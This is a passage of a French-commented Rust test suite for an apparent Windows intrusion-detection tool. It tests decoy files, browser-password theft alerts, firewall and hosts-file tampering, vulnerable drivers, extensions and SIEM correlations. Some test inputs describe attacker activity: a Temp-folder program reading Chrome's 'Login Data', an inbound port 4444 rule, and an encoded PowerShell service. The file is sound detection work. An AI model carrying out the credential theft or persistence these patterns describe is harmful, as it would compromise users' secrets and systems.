    assert!(est_vrai_leurre(touche_leurre_proprietaire(r"C:\$WINDOWS.~WS\Sources\Users\essai\0 IMG_5678.jpg", None)));
    // Le propriétaire n'est lu que pour un nom de leurre sous une racine de l'installateur, et c'est la racine elle-même
    let mut lues: Vec<String> = Vec::new();
    let mut lire = |objet: &str| {
        let xml = evenement_defender(4663, &[("ObjectName", objet), ("ProcessId", "0x1a2b")]);
        crate::hygiene::leurre_touche_parmi(&xml, &noms_de_test(), "C:", &mut |r| {
            lues.push(r.to_lowercase());
            true
        })
    };
    assert!(est_vrai_leurre(lire(r"C:\Users\essai\Documents\0 Factures 1234.docx")));
    assert!(lire(r"C:\$WINDOWS.~BT\NewOS\Users\essai\Documents\Rapport.docx").is_none());
    assert!(est_vrai_leurre(lire(r"D:\$WINDOWS.~BT\NewOS\0 Factures 1234.docx")));
    assert!(est_copie(lire(r"\\?\c:\$windows.~ws\Sources\0 Factures 1234.docx")));
    assert!(est_copie(lire(objet)));
    assert_eq!(lues, [r"c:\$windows.~ws", r"c:\$windows.~bt"]);
}

#[test]
fn leu_002_copie_seulement_sous_une_racine_fermee_en_ecriture() {
    // Contre-audit de fba84b7 (S5) : propriétaire admis ET écriture fermée sur la racine (liste d'acceptation S228-01 :
    // SYSTEM, Administrateurs, TrustedInstaller, comptes de service). Une racine possédée par SYSTEM mais héritant de C:\
    // « Utilisateurs authentifiés : modifier » laisserait un compte standard y créer un dossier (S2)
    use crate::hygiene::racine_admise;
    let objet = r"C:\$WINDOWS.~BT\NewOS\Users\essai\Documents\0 Factures 1234.docx";
    let ti = "S-1-5-80-956008885-3418522649-1831038044-1853292631-2271478464";
    for proprietaire in ["S-1-5-18", "S-1-5-32-544", ti] {
        assert!(racine_admise(Some(&securite_racine(proprietaire, &[]))), "{proprietaire}");
        assert!(est_copie(touche_leurre_securite(objet, Some(&securite_racine(proprietaire, &[])))), "{proprietaire}");
    }
    // Écriture d'un service précis et de TrustedInstaller admise (S228-01) ; refus d'écriture sans effet
    assert!(racine_admise(Some(&securite_racine("S-1-5-18", &[(ti, 0x1F_01FF), ("S-1-5-80-123-456", 0x13_01BF)]))));
    let mut refus = securite_racine("S-1-5-18", &[]);
    refus.aces.push(crate::natif::Ace { autorise: false, masque: 0x1F_01FF, sid: "S-1-5-11".into(), heritage_seul: false });
    assert!(racine_admise(Some(&refus)));
    // Racine SYSTEM avec écriture pour Utilisateurs authentifiés (modifier), Utilisateurs (créer un dossier ou un fichier),
    // Tout le monde, un compte : le leurre
    for (sid, masque) in [("S-1-5-11", 0x13_01BF), ("S-1-5-32-545", 0x4), ("S-1-5-32-545", 0x2), ("S-1-1-0", 0x1000_0000),
                          ("S-1-5-21-1111111111-2222222222-3333333333-1001", 0x1F_01FF), ("S-1-5-11", 0x4000_0000), ("S-1-5-80-0", 0x4)] {
        let s = securite_racine("S-1-5-18", &[(sid, masque)]);
        assert!(!racine_admise(Some(&s)), "{sid} {masque:#x}");
        let Some(crate::hygiene::LeurreTouche::Vrai { pid, .. }) = touche_leurre_securite(objet, Some(&s))
        else { panic!("{sid} {masque:#x} : le leurre") };
        assert_eq!(pid, 0x1a2b);
        assert!(est_vrai_leurre(touche_leurre_securite(r"C:\$WINDOWS.~WS\Sources\0 IMG_5678.jpg", Some(&s))), "$WINDOWS.~WS aussi");
    }
    // Entrée non reconnue, DACL nulle (lue comme Tout le monde en contrôle total), droits illisibles : le leurre
    let mut inconnue = securite_racine("S-1-5-18", &[]);
    inconnue.ace_inconnue = true;
    assert!(!racine_admise(Some(&inconnue)));
    let nulle = crate::natif::Securite { proprietaire: "S-1-5-18".into(), protege: false, ace_inconnue: false,
        aces: vec![crate::natif::Ace { autorise: true, masque: 0x1000_0000, sid: "S-1-1-0".into(), heritage_seul: false }] };
    assert!(!racine_admise(Some(&nulle)));
    assert!(!racine_admise(None));
    assert!(est_vrai_leurre(touche_leurre_securite(objet, None)));
    // Propriétaire hors liste avec des droits fermés : toujours le leurre (un service n'est pas un propriétaire admis)
    assert!(!racine_admise(Some(&securite_racine("S-1-5-80-123-456", &[]))));
    assert!(!racine_admise(Some(&securite_racine("S-1-5-21-1111111111-2222222222-3333333333-1001", &[]))));
}

#[test]
fn leu_002_avis_sur_la_racine_garde_seulement_s_il_est_negatif() {
    // Contre-audit de fba84b7 (S4) : un avis « admise » n'est jamais gardé (une racine supprimée puis recréée serait
    // encore crue) ; un avis négatif (refusée, illisible) est gardé 300 s ; hors délai : le leurre, rien de gardé
    use crate::hygiene::avis_racine;
    use std::time::Duration;
    let mut gardes = std::collections::HashMap::new();
    let t0 = std::time::Instant::now();
    let mut lectures = 0;
    let racine = r"C:\$windows.~bt";
    assert!(avis_racine(&mut gardes, racine, t0, || { lectures += 1; Some(true) }));
    assert!(avis_racine(&mut gardes, racine, t0, || { lectures += 1; Some(true) }));
    assert_eq!(lectures, 2, "avis admis relu à chaque fois");
    assert!(gardes.is_empty(), "avis admis jamais gardé");
    // Avis négatif : gardé, plus relu pendant 300 s (même avec une lecture qui dirait « admise »), relu après
    assert!(!avis_racine(&mut gardes, racine, t0, || { lectures += 1; Some(false) }));
    assert!(!avis_racine(&mut gardes, &racine.to_uppercase(), t0 + Duration::from_secs(299), || { lectures += 1; Some(true) }));
    assert_eq!(lectures, 3, "avis négatif gardé");
    assert!(avis_racine(&mut gardes, racine, t0 + Duration::from_secs(301), || { lectures += 1; Some(true) }));
    assert_eq!(lectures, 4, "avis négatif relu après 300 s");
    assert!(gardes.is_empty(), "l'avis négatif périmé est retiré quand l'avis admis est lu");
    // Hors délai : le leurre, rien de gardé, relu à l'appel suivant
    assert!(!avis_racine(&mut gardes, racine, t0, || { lectures += 1; None }));
    assert!(gardes.is_empty());
    assert!(avis_racine(&mut gardes, racine, t0, || { lectures += 1; Some(true) }));
    assert_eq!(lectures, 6);
    // Une entrée par racine : les deux racines gardées à part, borne de sûreté
    assert!(!avis_racine(&mut gardes, r"C:\$windows.~bt", t0, || Some(false)));
    assert!(!avis_racine(&mut gardes, r"C:\$windows.~ws", t0, || Some(false)));
    assert_eq!(gardes.len(), 2);
    for i in 0..10 {
        let _ = avis_racine(&mut gardes, &format!(r"X{i}:\$windows.~bt"), t0, || Some(false));
    }
    assert!(gardes.len() <= 4, "{}", gardes.len());
}

#[test]
fn leu_002_copie_dedupliquee_par_racine_et_programme() {
    // Contre-audit de R-11 (S3) : une ligne par racine et par programme toutes les 24 h, quel que soit le chemin (une boucle
    // de renommages sous la racine ne fait pas tourner le journal)
    use crate::hygiene::cle_copie_leurre as cle;
    let setup = r"C:\$WINDOWS.~BT\Sources\SetupHost.exe";
    let a = cle(setup, r"C:\$WINDOWS.~BT\NewOS\Users\essai\Documents\0 Factures 1234.docx");
    assert_eq!(a, cle(setup, r"C:\$WINDOWS.~BT\NewOS\Users\essai\Documents\renomme-1\0 Factures 1234.docx"));
    assert_eq!(a, cle(&setup.to_uppercase(), r"\\?\c:\$windows.~bt\x\0 IMG_5678.jpg"));
    assert_ne!(a, cle(r"C:\Users\essai\Downloads\copieur.exe", r"C:\$WINDOWS.~BT\NewOS\0 Factures 1234.docx"), "autre programme");
    assert_ne!(a, cle(setup, r"C:\$WINDOWS.~WS\Sources\0 Factures 1234.docx"), "autre racine");
    // La clé ne garde pas le nom du leurre
    assert!(!a.to_lowercase().contains("factures"), "{a}");
    // Au plus une ligne en 24 h pour cette clé
    let mut vues = std::collections::HashMap::new();
    let t = std::time::Instant::now();
    assert!(crate::vol_donnees::premiere_en_24h(&mut vues, a.clone(), t));
    assert!(!crate::vol_donnees::premiere_en_24h(&mut vues, cle(setup, r"C:\$WINDOWS.~BT\autre\0 Factures 1234.docx"), t));
}

#[test]
fn leu_002_cablage_copie_de_l_installateur() {
    // Le fil des 4663 passe par leurre_touche, avec le lecteur système et la lecture du propriétaire de la racine ; une
    // copie est journalisée une fois par racine et par programme toutes les 24 h, puis rien d'autre (ni alerte, ni SIEM,
    // ni suspension)
    let v = include_str!("vol_donnees.rs");
    let f = &v[v.find("abonner_avec_priorite(\"Security\", \"*[System[EventID=4663]]\"").expect("abonnement 4663")..];
    let copie = f.find("LeurreTouche::Copie").expect("branche copie");
    let suspension = f.find("suspendre_leurre(").expect("suspension");
    assert!(f.contains("crate::hygiene::leurre_touche(&xml)") && !v.contains("pid_touchant_leurre"), "4663 par leurre_touche");
    assert!(copie < suspension, "copie traitée avant la suspension");
    let branche = &f[copie..suspension];
    assert!(branche.contains("premiere_en_24h(&mut vues, crate::hygiene::cle_copie_leurre(") && branche.contains("texte_copie_leurre")
        && branche.contains("return"), "{branche}");
    assert!(!branche.contains("file.lock()") && !branche.contains("siem::"), "copie : ni alerte ni SIEM");
    let h = include_str!("hygiene.rs");
    let corps = |debut: &str| {
        let c = &h[h.find(debut).unwrap_or_else(|| panic!("{debut}"))..];
        c[..c.find("\n}").unwrap()].to_string()
    };
    let lt = corps("pub fn leurre_touche(");
    assert!(lt.contains("natif::lecteur_systeme()") && lt.contains("noms_leurres()") && lt.contains("&mut racine_installateur_admise"), "{lt}");
    // Contre-audit de R-11 (S1, S2, S5) : la copie n'est admise qu'après l'avis sur la racine (propriétaire et droits),
    // seulement dans la branche de la racine
    let p = corps("pub(crate) fn leurre_touche_parmi(");
    let racine = p.find("racine_installateur(&normal").expect("branche racine");
    let lecture = p.find("racine_admise_lue(&").expect("avis sur la racine");
    let copie = p.find("LeurreTouche::Copie").expect("copie");
    assert!(racine < lecture && lecture < copie, "{p}");
    assert_eq!(p.matches("racine_admise_lue(&").count(), 1, "{p}");
    // Décision : propriétaire admis ET écriture fermée (liste d'acceptation existante, S228-01)
    let d = corps("pub(crate) fn racine_admise(");
    assert!(d.contains("proprietaire_racine_admis(") && d.contains("politique::ouvert_en_ecriture("), "{d}");
    // Lecture réelle : à échéance, sans suivre de lien (ouvrir_droits), propriétaire et droits lus sur le même handle,
    // décision pure, avis négatif seul gardé
    let r = corps("fn racine_installateur_admise(");
    for attendu in ["avis_racine(", "natif::lecture_fichier(", "natif::ouvrir_droits(", "natif::lire_securite_handle(&f)", "racine_admise("] {
        assert!(r.contains(attendu), "{attendu} : {r}");
    }
    assert!(!r.contains("proprietaire_par_handle"), "un seul handle, une seule lecture : {r}");
    let a = corps("pub(crate) fn avis_racine(");
    assert!(a.contains("PROPRIETAIRE_RACINE_DUREE"), "{a}");
}

/// Cible surveillée par son nom (pas par sa place dans la table)
fn cible_vol(nom: &str) -> &'static crate::vol_donnees::Cible {
    crate::vol_donnees::CIBLES.iter().find(|c| c.nom == nom).unwrap_or_else(|| panic!("cible {nom}"))
}

fn evenement_vol(objet: &str, processus: &str) -> String {
    evenement_defender(4663, &[("ObjectName", objet), ("ProcessName", processus), ("ProcessId", "0x2c")])
}

#[test]
fn vol_001_positif() {
    use crate::vol_donnees::analyser;
    let mots_de_passe = r"C:\Users\essai\AppData\Local\Google\Chrome\User Data\Default";
    let dossiers = vec![(mots_de_passe.to_string(), cible_vol("mots de passe de Chrome"))];
    let objet = format!(r"{mots_de_passe}\Login Data");
    // Programme lancé depuis un dossier temporaire : Critique ; ailleurs : Alerte
    let a = analyser(&evenement_vol(&objet, r"C:\Users\essai\AppData\Local\Temp\voleur.exe"), &dossiers).expect("alerte");
    assert_eq!((a.regle.as_str(), a.niveau.as_str(), a.score, a.pid), ("VOL-001", "Critique", 10, Some(0x2c)));
    let a = analyser(&evenement_vol(&objet, r"C:\Outils\lecteur.exe"), &dossiers).expect("alerte");
    assert_eq!((a.niveau.as_str(), a.score), ("Alerte", 7));
    // Un « chrome.exe » qui n'est pas signé par Google n'est pas le propriétaire
    assert!(analyser(&evenement_vol(&objet, r"C:\Users\essai\Downloads\chrome.exe"), &dossiers).is_some());
}

#[test]
fn vol_001_negatif() {
    use crate::vol_donnees::analyser;
    let d = dossier_regle("vol1");
    let dossier = d.to_string_lossy().to_string();
    let dossiers = vec![(dossier.clone(), cible_vol("mots de passe de Chrome"))];
    std::fs::create_dir_all(d.join("Network")).unwrap();
    // Fichier hors des dossiers surveillés ; dossier parcouru (aucune donnée lue) ; notre propre service
    assert!(analyser(&evenement_vol(r"C:\Users\essai\Documents\note.txt", r"C:\Outils\lecteur.exe"), &dossiers).is_none());
    assert!(analyser(&evenement_vol(&d.join("Network").to_string_lossy(), r"C:\Outils\lecteur.exe"), &dossiers).is_none());
    let nous = std::env::current_exe().unwrap().to_string_lossy().to_string();
    assert!(analyser(&evenement_vol(&d.join("Login Data").to_string_lossy(), &nous), &dossiers).is_none());
    let _ = std::fs::remove_dir_all(&d);
    // Même programme et même cible : une alerte par 24 h
    use crate::vol_donnees::premiere_en_24h;
    let mut vues = std::collections::HashMap::new();
    let t0 = std::time::Instant::now();
    assert!(premiere_en_24h(&mut vues, "lecteur|cookies".into(), t0));
    assert!(!premiere_en_24h(&mut vues, "lecteur|cookies".into(), t0 + std::time::Duration::from_secs(3600)));
    assert!(premiere_en_24h(&mut vues, "lecteur|mots de passe".into(), t0 + std::time::Duration::from_secs(3600)), "autre cible");
    assert!(premiere_en_24h(&mut vues, "lecteur|cookies".into(), t0 + std::time::Duration::from_secs(90_000)), "24 h passées");
}

#[test]
fn vol_vues_bornees() {
    // R11-B : la table des vues (VOL-001 et copies de leurres) ne grandit pas sans fin : entrées de plus de 24 h purgées à
    // chaque nouvelle entrée, puis table vidée au plafond
    use crate::vol_donnees::{premiere_en_24h, VUES_MAX};
    let mut vues = std::collections::HashMap::new();
    let t0 = std::time::Instant::now();
    for i in 0..VUES_MAX {
        assert!(premiere_en_24h(&mut vues, format!("cle {i}"), t0));
    }
    assert_eq!(vues.len(), VUES_MAX);
    assert!(premiere_en_24h(&mut vues, "une de plus".into(), t0 + std::time::Duration::from_secs(60)));
    assert!(vues.len() <= VUES_MAX, "plafond : {}", vues.len());
    // Purge : 24 h plus tard, seules les entrées récentes restent
    let t1 = t0 + std::time::Duration::from_secs(90_000);
    assert!(premiere_en_24h(&mut vues, "lendemain".into(), t1));
    assert_eq!(vues.len(), 1, "entrées de plus de 24 h purgées");
    assert!(!premiere_en_24h(&mut vues, "lendemain".into(), t1 + std::time::Duration::from_secs(60)), "toujours une fois par 24 h");
}

// ------------------------------------------------------------ SYS, PIL, EXT : hosts, pare-feu, pilotes, extensions (PR 3.10)
// Décisions moniteur::alerte_hosts, parefeu::traduire (événements du journal du pare-feu synthétiques),
// hygiene::pilotes_vulnerables (vrais fichiers temporaires) et hygiene::nouvelles_extensions (sans fichier de données).

#[test]
fn sys_001_positif() {
    use crate::moniteur::relever_hosts;
    let mut connue = "empreinte-avant".to_string();
    let a = relever_hosts(&mut connue, "empreinte-apres".into()).expect("hosts modifié");
    assert_eq!((a.regle.as_str(), a.niveau.as_str(), a.score), ("SYS-001", "Alerte", 3));
    assert_eq!(connue, "empreinte-apres");
    // PR 3.10 : changement fait pendant une panne de lecture, signalé au retour du fichier
    assert!(relever_hosts(&mut connue, String::new()).is_none());
    assert_eq!(connue, "empreinte-apres", "empreinte connue gardée pendant la panne");
    assert!(relever_hosts(&mut connue, "empreinte-modifiee".into()).is_some());
}

#[test]
fn sys_001_negatif() {
    use crate::moniteur::relever_hosts;
    // Même empreinte (nos propres écritures mettent l'empreinte connue à jour avant le contrôle)
    let mut connue = "empreinte".to_string();
    assert!(relever_hosts(&mut connue, "empreinte".into()).is_none());
    // PR 3.10 : fichier illisible, puis relu inchangé : rien (avant : deux alertes à tort)
    assert!(relever_hosts(&mut connue, String::new()).is_none());
    assert!(relever_hosts(&mut connue, "empreinte".into()).is_none());
    // Illisible au démarrage : le premier relevé lisible devient la référence
    let mut connue = String::new();
    assert!(relever_hosts(&mut connue, "empreinte".into()).is_none());
    assert_eq!(connue, "empreinte");
}

/// Événement du journal du pare-feu (Microsoft-Windows-Windows Firewall With Advanced Security/Firewall)
fn regle_parefeu(id: u32, donnees: &[(&str, &str)], signataire: &str) -> Option<(String, String)> {
    let sig = signataire.to_string();
    crate::parefeu::traduire(&evenement_defender(id, donnees), &|_| sig.clone()).and_then(|(_, a)| a).map(|a| (a.regle, a.niveau))
}

#[test]
fn sys_002_positif() {
    // Port entrant ouvert en ligne de commande (netsh) : Alerte
    let netsh = [("RuleName", "porte"), ("Direction", "1"), ("Action", "3"), ("LocalPorts", "4444"), ("ModifyingApplication", r"C:\Windows\System32\netsh.exe")];
    assert_eq!(regle_parefeu(2004, &netsh, "Microsoft Windows"), regle_et_niveau("SYS-002", "Alerte"));
    // Règle modifiée par un programme non signé (fichier réel, signataire vide) : Critique
    let d = dossier_regle("sys2");
    let outil = d.join("outil.exe");
    std::fs::write(&outil, b"MZ").unwrap();
    let outil = outil.to_string_lossy().to_string();
    let r = regle_parefeu(2005, &[("RuleName", "r"), ("Direction", "2"), ("Action", "2"), ("ModifyingApplication", &outil)], "");
    let _ = std::fs::remove_dir_all(&d);
    assert_eq!(r, regle_et_niveau("SYS-002", "Critique"));
}

#[test]
fn sys_002_negatif() {
    // Nos propres règles (blocages, isolements), même entrantes et posées par netsh ; règle sortante changée par
    // Windows ; événement sans rapport
    assert_eq!(regle_parefeu(2004, &[("RuleName", "deR4Tizer isolement"), ("Direction", "1"), ("Action", "3"),
                                     ("ModifyingApplication", r"C:\Windows\System32\netsh.exe")], "Microsoft Windows"), None);
    assert_eq!(regle_parefeu(2004, &[("RuleName", "r"), ("Direction", "2"), ("Action", "3"), ("ModifyingApplication", r"C:\Windows\System32\svchost.exe")], "Microsoft Windows"), None);
    assert_eq!(regle_parefeu(2010, &[("RuleName", "r")], ""), None);
}

#[test]
fn sys_003_positif() {
    // Toutes les règles supprimées par un autre auteur que Windows : Critique
    assert_eq!(regle_parefeu(2059, &[("ModifyingApplication", r"C:\Users\essai\AppData\Local\Temp\x.exe")], ""), regle_et_niveau("SYS-003", "Critique"));
}

#[test]
fn sys_003_negatif() {
    // Actualisation de la stratégie de groupe par svchost de Windows : Info (le retour des règles est vérifié une minute
    // plus tard par surveiller_regles) ; un « svchost.exe » hors de Windows reste Critique
    let svchost = format!(r"{}\System32\svchost.exe", crate::natif::dossier_windows());
    assert_eq!(regle_parefeu(2059, &[("ModifyingApplication", &svchost)], "Microsoft Windows"), regle_et_niveau("SYS-003", "Info"));
    assert_eq!(regle_parefeu(2059, &[("ModifyingApplication", r"C:\Users\essai\svchost.exe")], ""), regle_et_niveau("SYS-003", "Critique"));
}

#[test]
fn pil_001_positif() {
    use std::collections::HashSet;
    let d = dossier_regle("pil1");
    let pilote = d.join("vulnerable.sys");
    std::fs::write(&pilote, b"pilote vulnerable de test").unwrap();
    let connus: HashSet<String> = [crate::hygiene::empreinte_fichier(&pilote).unwrap()].into();
    let mut deja = HashSet::new();
    let a = crate::hygiene::pilotes_vulnerables(vec![pilote.clone()], &connus, &mut deja);
    assert_eq!(a.iter().map(|a| (a.regle.as_str(), a.niveau.as_str())).collect::<Vec<_>>(), [("PIL-001", "Critique")]);
    // Déjà signalé : plus d'alerte
    assert!(crate::hygiene::pilotes_vulnerables(vec![pilote], &connus, &mut deja).is_empty());
    let _ = std::fs::remove_dir_all(&d);
}

#[test]
fn pil_001_negatif() {
    use std::collections::HashSet;
    let d = dossier_regle("pil1n");
    let sain = d.join("sain.sys");
    std::fs::write(&sain, b"pilote sain").unwrap();
    // Même contenu qu'un pilote connu, mais pas un .sys
    let texte = d.join("copie.txt");
    std::fs::write(&texte, b"pilote vulnerable de test").unwrap();
    let connus: HashSet<String> = [crate::hygiene::empreinte_fichier(&texte).unwrap()].into();
    let a = crate::hygiene::pilotes_vulnerables(vec![sain, texte, d.join("absent.sys")], &connus, &mut HashSet::new());
    let _ = std::fs::remove_dir_all(&d);
    assert!(a.is_empty());
}

fn extension(id: &str, dangereuse: bool) -> crate::hygiene::Extension {
    crate::hygiene::Extension { navigateur: "Chrome".into(), id: id.into(), nom: format!("Extension {id}"), version: "1.0".into(),
                                permissions: if dangereuse { "<all_urls>, cookies".into() } else { "storage".into() }, dangereuse, depuis: String::new() }
}

#[test]
fn ext_001_positif() {
    use crate::hygiene::nouvelles_extensions;
    let mut connues = std::collections::HashMap::new();
    assert!(nouvelles_extensions(&mut [extension("a", false)], &mut connues, true).is_empty(), "premier relevé : apprentissage");
    let mut liste = [extension("a", false), extension("b", true), extension("c", false)];
    let a = nouvelles_extensions(&mut liste, &mut connues, false);
    assert_eq!(a.iter().map(|a| (a.regle.as_str(), a.niveau.as_str())).collect::<Vec<_>>(), [("EXT-001", "Alerte"), ("EXT-001", "Info")]);
    assert!(a[0].raisons.contains("permissions sensibles"));
    assert!(!liste[1].depuis.is_empty(), "date de première vue notée");
}

#[test]
fn ext_001_negatif() {
    use crate::hygiene::nouvelles_extensions;
    let mut connues = std::collections::HashMap::from([("Chrome|a".to_string(), "2026-10-01 10:00:00".to_string())]);
    let mut liste = [extension("a", true)];
    // Déjà connue : rien, et sa date de première vue est reprise ; même identifiant dans un autre navigateur : nouvelle
    assert!(nouvelles_extensions(&mut liste, &mut connues, false).is_empty());
    assert_eq!(liste[0].depuis, "2026-10-01 10:00:00");
    let mut autre = [crate::hygiene::Extension { navigateur: "Edge".into(), ..extension("a", false) }];
    assert_eq!(nouvelles_extensions(&mut autre, &mut connues, false).len(), 1);
}

// ------------------------------------------------------------ COR : corrélations du SIEM (PR 3.11)
// siem::Correlation::analyser sur des événements synthétiques (journaux Sécurité et Système déjà traduits). Les
// incidents portent « R<n> » ; le registre les publie en COR-R<n> (siem::regle_correlation). COR-R10 n'est pas exercée :
// sa vérification (hygiene::pilote_vulnerable) télécharge la liste LOLDrivers.

pub(crate) fn evenement_siem(type_: &str, champs: &[(&str, &str)]) -> crate::siem::Evenement {
    let mut e = crate::siem::Evenement { heure: "2026-10-27 01:00:00".into(), source: "securite".into(), type_: type_.into(),
                                         niveau: "Alerte".into(), message: format!("événement {type_}"), ..Default::default() };
    for (c, v) in champs {
        match *c {
            "ip" => e.ip = v.to_string(),
            "utilisateur" => e.utilisateur = v.to_string(),
            "processus" => e.processus = v.to_string(),
            "destination" => e.destination = v.to_string(),
            "message" => e.message = v.to_string(),
            "niveau" => e.niveau = v.to_string(),
            "source" => e.source = v.to_string(),
            "mitre" => e.mitre = v.to_string(),
            "sid" => e.sid = v.to_string(),
            _ => panic!("champ {c}"),
        }
    }
    e
}

/// Incidents levés par une suite d'événements : (règle, niveau)
fn incidents(evenements: &[crate::siem::Evenement]) -> Vec<(String, String)> {
    let mut c = crate::siem::Correlation::default();
    evenements.iter().flat_map(|e| c.analyser(e)).map(|i| (i.regle, i.niveau)).collect()
}

/// Échecs d'ouverture de session depuis le réseau local (une adresse publique lèverait aussi COR-R9)
fn echecs(n: usize, ip: &str) -> Vec<crate::siem::Evenement> {
    (0..n).map(|_| evenement_siem("echec-session", &[("ip", ip), ("utilisateur", "essai")])).collect()
}

#[test]
fn cor_r1_positif() {
    // Cinq échecs d'ouverture de session depuis la même source en 5 minutes : Alerte, une seule fois
    let i = incidents(&echecs(7, "192.168.1.10"));
    assert_eq!(i, [("R1".to_string(), "Alerte".to_string())]);
}

#[test]
fn cor_r1_negatif() {
    // Quatre échecs ; cinq échecs répartis sur deux sources
    assert!(incidents(&echecs(4, "192.168.1.10")).is_empty());
    let mut e = echecs(3, "192.168.1.10");
    e.extend(echecs(2, "192.168.1.11"));
    assert!(incidents(&e).is_empty());
}

#[test]
fn cor_r2_positif() {
    let mut e = echecs(5, "192.168.1.10");
    e.push(evenement_siem("ouverture-session", &[("ip", "192.168.1.10"), ("utilisateur", "essai")]));
    let i = incidents(&e);
    assert!(i.contains(&("R2".to_string(), "Critique".to_string())), "{i:?}");
}

#[test]
fn cor_r2_negatif() {
    // Session ouverte après quatre échecs ; après cinq échecs d'une autre source
    let mut e = echecs(4, "192.168.1.10");
    e.push(evenement_siem("ouverture-session", &[("ip", "192.168.1.10"), ("utilisateur", "essai")]));
    assert!(incidents(&e).is_empty());
    let mut e = echecs(5, "192.168.1.11");
    e.push(evenement_siem("ouverture-session", &[("ip", "192.168.1.10"), ("utilisateur", "autre")]));
    assert!(!incidents(&e).iter().any(|(r, _)| r == "R2"));
}

#[test]
fn cor_r3_positif() {
    // Compte créé puis ajouté aux Administrateurs : R3 Critique ; compte existant ajouté : R3b Alerte
    let e = [evenement_siem("compte-cree", &[("destination", r"POSTE\nouveau")]),
             evenement_siem("ajout-administrateurs", &[("processus", r"POSTE\nouveau")])];
    assert_eq!(incidents(&e), [("R3".to_string(), "Critique".to_string())]);
    assert_eq!(incidents(&[evenement_siem("ajout-administrateurs", &[("processus", r"POSTE\ancien")])]), [("R3b".to_string(), "Alerte".to_string())]);
}

#[test]
fn cor_r3_negatif() {
    // Compte créé sans ajout aux Administrateurs ; même ajout signalé une seule fois par heure
    assert!(incidents(&[evenement_siem("compte-cree", &[("destination", r"POSTE\nouveau")])]).is_empty());
    let ajout = evenement_siem("ajout-administrateurs", &[("processus", r"POSTE\ancien")]);
    assert_eq!(incidents(&[ajout.clone(), ajout]).len(), 1);
}

/// Audit du 2026-11-23, B-5-02 : « compte créé » et « ajouté aux Administrateurs » rapprochés par le SID quand les deux
/// sont connus, sinon par le nom exact normalisé ; plus par sous-chaîne (« adm » créé, « admin2 » ajouté : faux Critique)
#[test]
fn cor_r3_compte_exact_pas_sous_chaine() {
    use crate::siem::meme_compte;
    // Faux positif d'avant : un compte « adm » créé, un compte existant « admin2 » ajouté : R3b, pas R3
    let e = [evenement_siem("compte-cree", &[("destination", r"POSTE\adm")]),
             evenement_siem("ajout-administrateurs", &[("processus", r"POSTE\admin2")])];
    assert_eq!(incidents(&e), [("R3b".to_string(), "Alerte".to_string())]);
    // Vrai positif : même nom, casse et domaine près
    let e = [evenement_siem("compte-cree", &[("destination", r"POSTE\Adm")]),
             evenement_siem("ajout-administrateurs", &[("processus", r"poste\adm")])];
    assert_eq!(incidents(&e), [("R3".to_string(), "Critique".to_string())]);
    // SID des deux côtés : il décide (nom absent du 4732 d'un compte local : MemberName « - », SID à sa place)
    let sid = "S-1-5-21-1-2-3-1005";
    let e = [evenement_siem("compte-cree", &[("destination", r"POSTE\nouveau"), ("sid", sid)]),
             evenement_siem("ajout-administrateurs", &[("processus", sid), ("sid", sid)])];
    assert_eq!(incidents(&e), [("R3".to_string(), "Critique".to_string())]);
    assert!(meme_compte((r"POSTE\nouveau", sid), (sid, &sid.to_lowercase())));
    assert!(!meme_compte((r"POSTE\nouveau", sid), (r"POSTE\nouveau", "S-1-5-21-1-2-3-1006")), "même nom, autre SID : un autre compte");
    assert!(meme_compte((r"POSTE\nouveau", sid), (r"POSTE\nouveau", "")), "SID d'un seul côté : le nom exact");
    for (cree, ajoute) in [("adm", "admin2"), ("admin2", "adm"), ("", ""), ("-", "-"), (r"POSTE\", r"AUTRE\"), ("nouveau", "nouveau2")] {
        assert!(!meme_compte((cree, ""), (ajoute, "")), "{cree:?} / {ajoute:?}");
    }
    crate::tests::torturer_texte(r"POSTE\nouveau", &mut |t| { let _ = meme_compte((t, ""), (r"POSTE\nouveau", "")); });
    crate::tests::torturer_texte(sid, &mut |t| { let _ = meme_compte(("a", t), ("a", sid)); let _ = meme_compte(("a", sid), (t, t)); });
}

/// B-5-02 de bout en bout : 4720 puis 4732 d'un compte local (MemberName « - », MemberSid) traduits du XML : R3 Critique
/// par le SID ; un autre compte local ajouté : R3b
#[test]
fn cor_r3_bout_en_bout_par_sid() {
    let sid = "S-1-5-21-1-2-3-1005";
    let cree = evenement_defender(4720, &[("TargetUserName", "nouveau"), ("TargetDomainName", "POSTE"), ("TargetSid", sid),
        ("SubjectUserName", "admin"), ("SubjectDomainName", "POSTE")]);
    let ajout = |membre: &str| evenement_defender(4732, &[("MemberName", "-"), ("MemberSid", membre), ("TargetUserName", "Administrateurs"),
        ("TargetSid", "S-1-5-32-544"), ("SubjectUserName", "admin"), ("SubjectDomainName", "POSTE")]);
    let t = |x: &str| crate::siem::traduire(x).expect("événement traduit");
    assert_eq!(incidents(&[t(&cree), t(&ajout(sid))]), [("R3".to_string(), "Critique".to_string())]);
    assert_eq!(incidents(&[t(&cree), t(&ajout("S-1-5-21-1-2-3-1006"))]), [("R3b".to_string(), "Alerte".to_string())]);
}

#[test]
fn cor_r4_positif() {
    assert_eq!(incidents(&[evenement_siem("journal-efface", &[("message", "journal Sécurité effacé")])]), [("R4".to_string(), "Critique".to_string())]);
}

#[test]
fn cor_r4_negatif() {
    // Le même effacement n'est signalé qu'une fois par heure ; un autre type d'événement ne compte pas
    let e = evenement_siem("journal-efface", &[("message", "journal Sécurité effacé")]);
    assert_eq!(incidents(&[e.clone(), e]).len(), 1);
    assert!(incidents(&[evenement_siem("processus-cree", &[("message", "journal Sécurité effacé")])]).is_empty());
}

#[test]
fn cor_r5_positif() {
    for m in [r"service « maj » : C:\Users\essai\AppData\Local\Temp\svc.exe", r"service « x » : powershell -enc AAAA", r"service « y » : C:\ProgramData\outil\svc.exe"] {
        let e = evenement_siem("service-installe", &[("message", m), ("processus", m), ("destination", r"C:\Users\essai\AppData\Local\Temp\svc.exe")]);
        assert_eq!(incidents(&[e]), [("R5".to_string(), "Critique".to_string())], "{m}");
    }
}

#[test]
fn cor_r5_negatif() {
    // Services installés dans Program Files ou Windows
    for m in [r"service « Éditeur » : C:\Program Files\Editeur\service.exe", r"service « wuauserv » : C:\Windows\System32\svchost.exe -k netsvcs"] {
        let e = evenement_siem("service-installe", &[("message", m), ("processus", m), ("destination", r"C:\Program Files\Editeur\service.exe")]);
        assert!(incidents(&[e]).is_empty(), "{m}");
    }
}

/// Événement 7045 tel que la corrélation le reçoit : du XML à la file (`preparer` : secrets masqués)
fn service_installe(nom: &str, image: &str) -> crate::siem::Evenement {
    let xml = evenement_defender(7045, &[("ServiceName", nom), ("ImagePath", image)]);
